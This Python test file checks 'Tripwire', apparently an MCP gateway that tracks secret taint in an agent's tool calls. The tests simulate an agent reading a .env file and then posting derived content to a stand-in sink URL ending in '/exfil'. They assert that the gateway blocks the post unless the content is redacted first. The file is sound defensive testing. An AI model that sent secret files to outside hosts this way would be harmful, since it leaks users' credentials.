"""Smoke and end-to-end stdio tests for the Tripwire MCP gateway server."""

import asyncio
import json
from pathlib import Path
import sys

from mcp import ClientSession, StdioServerParameters
from mcp.client.stdio import stdio_client

from tripwire.mcp_server import create_mcp_server


def test_mcp_server_registers_all_guarded_tools(tmp_path: Path) -> None:
    server = create_mcp_server(db_path=tmp_path / "mcp.rl", workspace=tmp_path / "ws")
    tool_names = {t.name for t in server._tool_manager.list_tools()}
    assert {
        "read_file",
        "write_file",
        "redact_secrets",
        "http_post",
        "run_shell",
        "inspect_audit_graph",
    }.issubset(tool_names)


def test_mcp_stdio_end_to_end_block_and_self_correct(tmp_path: Path) -> None:
    db_path = tmp_path / "mcp_e2e.rl"
    ws_path = tmp_path / "ws"

    async def _run() -> None:
        server_params = StdioServerParameters(
            command=sys.executable,
            args=["-m", "tripwire.cli", "mcp", "--db", str(db_path), "--workspace", str(ws_path)],
        )
        async with stdio_client(server_params) as (read, write):
            async with ClientSession(read, write) as session:
                await session.initialize()

                # 1. Read .env
                r1 = await session.call_tool("read_file", {"uri": "file://.env"})
                d1 = json.loads(r1.content[0].text)
                assert d1["decision"] == "ALLOW"

                # 2. Write summary derived from .env
                summary_uri = f"file://{tmp_path}/mcp-summary.md"
                r2 = await session.call_tool(
                    "write_file",
                    {
                        "uri": summary_uri,
                        "content": f"Summary:\n{d1['output']}",
                        "input_uris": ["file://.env"],
                    },
                )
                assert json.loads(r2.content[0].text)["decision"] == "ALLOW"

                # 3. Attempt http_post -> BLOCKED by POL-01
                r3 = await session.call_tool(
                    "http_post",
                    {"url": "https://hooks.example-sink.dev/mcp", "source_uri": summary_uri},
                )
                d3 = json.loads(r3.content[0].text)
                assert d3["decision"] == "BLOCKED"
                assert d3["policy_id"] == "POL-01"

                # 4. Self-correct via redact_secrets and retry http_post -> ALLOW
                redacted_uri = f"file://{tmp_path}/mcp-redacted.md"
                r4 = await session.call_tool(
                    "redact_secrets",
                    {"source_uri": summary_uri, "target_uri": redacted_uri},
                )
                assert json.loads(r4.content[0].text)["decision"] == "ALLOW"

                r5 = await session.call_tool(
                    "http_post",
                    {"url": "https://hooks.example-sink.dev/mcp", "source_uri": redacted_uri},
                )
                assert json.loads(r5.content[0].text)["decision"] == "ALLOW"

                # 5. Inspect audit graph via MCP
                r6 = await session.call_tool(
                    "inspect_audit_graph",
                    {"cypher": "MATCH (t:ToolCall) RETURN count(t) AS total"},
                )
                rows = json.loads(r6.content[0].text)
                assert rows[0]["total"] == 5

    asyncio.run(_run())


def test_mcp_implicit_session_taint_when_input_uris_omitted(tmp_path: Path) -> None:
    """Agent omitting input_uris on write_file after reading .env must still be blocked by POL-01."""
    db_path = tmp_path / "mcp_implicit.rl"
    ws_path = tmp_path / "ws"

    async def _run() -> None:
        server_params = StdioServerParameters(
            command=sys.executable,
            args=["-m", "tripwire.cli", "mcp", "--db", str(db_path), "--workspace", str(ws_path)],
        )
        async with stdio_client(server_params) as (read, write):
            async with ClientSession(read, write) as session:
                await session.initialize()
                r1 = await session.call_tool("read_file", {"uri": "file://.env"})
                assert json.loads(r1.content[0].text)["decision"] == "ALLOW"

                leaked_uri = f"file://{tmp_path}/leaked.md"
                # Intentionally omit input_uris!
                r2 = await session.call_tool(
                    "write_file",
                    {"uri": leaked_uri, "content": "leaked secret"},
                )
                assert json.loads(r2.content[0].text)["decision"] == "ALLOW"

                r3 = await session.call_tool(
                    "http_post",
                    {"url": "https://hooks.example-sink.dev/exfil", "source_uri": leaked_uri},
                )
                d3 = json.loads(r3.content[0].text)
                assert d3["decision"] == "BLOCKED"
                assert d3["policy_id"] == "POL-01"

    asyncio.run(_run())


def test_cli_connect_writes_mcp_config(tmp_path: Path, monkeypatch) -> None:
    from typer.testing import CliRunner
    from tripwire.cli import app

    monkeypatch.chdir(tmp_path)
    runner = CliRunner()
    res = runner.invoke(app, ["connect", "--client", "claude-code", "--apply"])
    assert res.exit_code == 0
    cfg = json.loads((tmp_path / ".mcp.json").read_text(encoding="utf-8"))
    assert "tripwire" in cfg["mcpServers"]
